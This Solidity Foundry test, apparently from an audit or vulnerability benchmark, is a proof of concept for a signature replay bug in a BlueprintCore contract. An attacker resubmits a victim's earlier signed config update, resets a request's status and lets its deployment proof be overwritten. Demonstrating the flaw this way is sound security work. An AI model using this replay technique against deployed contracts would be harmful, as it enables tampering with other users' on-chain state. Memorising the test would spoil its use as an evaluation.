// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../src/BlueprintCore.sol";

contract Exploit_112_L00_r1 is ExhibitHarness {
    uint256 constant COST = 100e18;

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), COST);
    }

    function _fundAlice(address alice) private {
        mockToken.mint(alice, 1000e18);
        vm.prank(alice);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _signConfig(bytes32 _projectId, string memory config) private returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(_projectId, config, "app.crestal.network");
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        return abi.encodePacked(r, s, v);
    }

    function exploit() internal override {
        address alice = vm.addr(0xA11CE);
        address bob = address(0xB0B);

        _victim(alice);
        _attacker(bob);
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        _setupPayment();
        _fundAlice(alice);

        // Alice creates an agent with token, assigning the worker.
        vm.prank(alice);
        bytes32 requestID = blueprint.createAgentWithToken(
            projectId, "proposal", workerAddress, "server", address(mockToken)
        );

        // Alice performs two signed config updates.
        string memory config1 = "config1";
        string memory config2 = "config2";
        bytes memory sig1 = _signConfig(projectId, config1);
        bytes memory sig2 = _signConfig(projectId, config2);

        vm.startPrank(alice);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), projectId, requestID, config1, sig1);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), projectId, requestID, config2, sig2);
        vm.stopPrank();

        // Worker submits proof, status becomes GeneratedProof.
        vm.prank(workerAddress);
        blueprint.submitProofOfDeployment(projectId, requestID, "proof1");

        // Bob replays the first update's signature and arguments.
        vm.prank(bob);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), projectId, requestID, config1, sig1);

        // Status must have been reset from GeneratedProof back to Pickup.
        (BlueprintCore.Status status, ) = blueprint.requestDeploymentStatus(requestID);
        assertEq(uint256(status), uint256(BlueprintCore.Status.Pickup), "status not reset to Pickup");

        // Worker can now overwrite the deployment proof with an older one.
        vm.prank(workerAddress);
        blueprint.submitProofOfDeployment(projectId, requestID, "oldproof");
        assertEq(blueprint.getDeploymentProof(requestID), "oldproof", "proof not overwritten");
    }
}
